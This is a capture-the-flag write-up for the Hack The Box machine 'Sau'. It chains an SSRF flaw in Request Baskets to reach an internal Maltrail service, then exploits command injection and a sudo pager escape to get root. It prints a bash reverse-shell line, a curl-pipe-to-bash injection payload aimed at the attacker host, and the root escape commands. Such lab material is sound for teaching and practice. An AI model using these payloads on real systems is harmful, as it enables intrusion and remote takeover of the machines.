
# **Hack The Box — Sau Write-Up**
![](images/1.png)
**Platform:** Hack The Box  
**Difficulty:** Easy  
**Operating System:** Linux

**Lab network details**

- Attacker machine: `10.10.14.25`
    
- Target machine: `10.10.11.224`
    
- Attacker prompt: `iamwhoiam@stp369`
    

_The IP addresses are example replacements. Update them if your current HTB VPN session assigns different addresses._

## **1. Reconnaissance**

I started by scanning all TCP ports to identify the services available on the target.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Sau]
└─$ nmap -sC -sV -p- -oN sau_full.nmap 10.10.11.224
```

The scan identified three interesting ports:

|Port|State|Service|
|---|---|---|
|22/tcp|open|SSH|
|80/tcp|filtered|HTTP|
|55555/tcp|open|HTTP|

Port 80 was marked as `filtered`, meaning Nmap could not determine whether the port was open or closed because packets were being filtered.

Instead of focusing on that port immediately, I investigated the service running on port 55555.

It was hosting **Request Baskets v1.2.1**, a web application that creates temporary HTTP endpoints called baskets. These endpoints can collect incoming requests and forward them to other destinations.

Researching this version revealed **CVE-2023-27163**, an SSRF vulnerability. It allows a basket to send requests to internal services and, when configured appropriately, return their responses.

This provided a possible route to investigate the HTTP service on localhost port 80.

## **2. Initial Access**

### **2.1 Exploiting Request Baskets**

I opened the Request Baskets interface through port 55555 and created a new basket.

The important configuration was:

```
forward_url: http://127.0.0.1:80
proxy_response: enabled
```

The `forward_url` directs requests to the target's own loopback interface, while `proxy_response` makes the internal response available through the basket.

On my initial attempt, I had not enabled response proxying, so I did not receive the expected application response. After correcting the configuration, the internal service responded with a page identifying itself as **Maltrail v0.53**.

This confirmed that the SSRF could reach a web application that was not directly accessible through the target's external interface.

### **2.2 Identifying command injection**

Further investigation revealed that the Maltrail login functionality was vulnerable to unauthenticated command injection.

The problem was in the handling of the `username` parameter. User-controlled input was incorporated into a shell command without being properly sanitized.

To obtain a reverse shell, I first created a script on the attacker machine.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Sau]
└─$ nano shell.sh
```

Script contents:

```
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.25/9001 0>&1
```

I then started a simple HTTP server to host the script:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Sau]
└─$ python3 -m http.server 8000
```

In another terminal, I prepared a Netcat listener:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Sau]
└─$ nc -lvnp 9001
```

### **2.3 Triggering the injection through the SSRF**

Since the internal application was reachable through Request Baskets, I sent the crafted login request through the basket endpoint.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Sau]
└─$ curl 'http://10.10.11.224:55555/<basket_id>/login' \
  --data 'username=;curl+http://10.10.14.25:8000/shell.sh|bash'
```

Replace `<basket_id>` with the identifier of the basket you created.

The injected command uses a semicolon to separate the injected shell expression from the original command. It retrieves `shell.sh` from the attacker machine and pipes the downloaded content into Bash.

After the request was processed, the listener received a connection from the target.

The resulting shell provided access as the `puma` user.

```
puma@sau:~$ whoami
puma
```

I then checked the user's home directory and retrieved the user flag:

```
puma@sau:~$ cat user.txt
```

## **3. Privilege Escalation**

With initial access established, I checked the sudo permissions assigned to `puma`.

```
puma@sau:~$ sudo -l
```

The result showed:

```
User puma may run the following commands on sau:
    (ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

This permission allows `puma` to execute the status command for `trail.service` as root without entering a password.

At first, this might appear to be a harmless administrative permission. However, `systemctl status` can display its output using a pager such as `less` when the output exceeds the available terminal height.

Because the command is executed through sudo, the pager can inherit root privileges. The `less` pager supports shell escapes, which creates an opportunity to obtain a privileged shell.

### **3.1 Escaping from the pager**

Execute the permitted systemctl command:

```
puma@sau:~$ sudo /usr/bin/systemctl status trail.service
```

When the output opens in the pager, enter:

```
!sh
```

This launches a shell from the pager.

Verify the current account:

```
# whoami
root
```

The command confirms that we have successfully escalated privileges to root.

Finally, retrieve the root flag:

```
# cat /root/root.txt
```

Root access achieved
![](images/2.png)

## **4. What I Learned**

Sau demonstrates how multiple seemingly unrelated security weaknesses can be chained together to compromise a Linux machine.

- **SSRF:** Request Baskets provided access to an internal web service that could not be reached directly.
    
- **Command injection:** Maltrail's unsafe handling of the login username allowed operating-system command execution.
    
- **Reverse shell:** Hosting a script on the attacker machine provided an interactive connection back from the target.
    
- **Sudo misconfiguration:** An apparently restricted `systemctl status` permission exposed a root-level pager escape.
    

One important lesson from this machine was not to treat a filtered port as an immediate dead end. An SSRF vulnerability in another exposed service can provide access to internal applications.

I also learned to inspect application configuration carefully. Missing the `proxy_response` option initially prevented me from seeing the internal response and cost additional enumeration time.
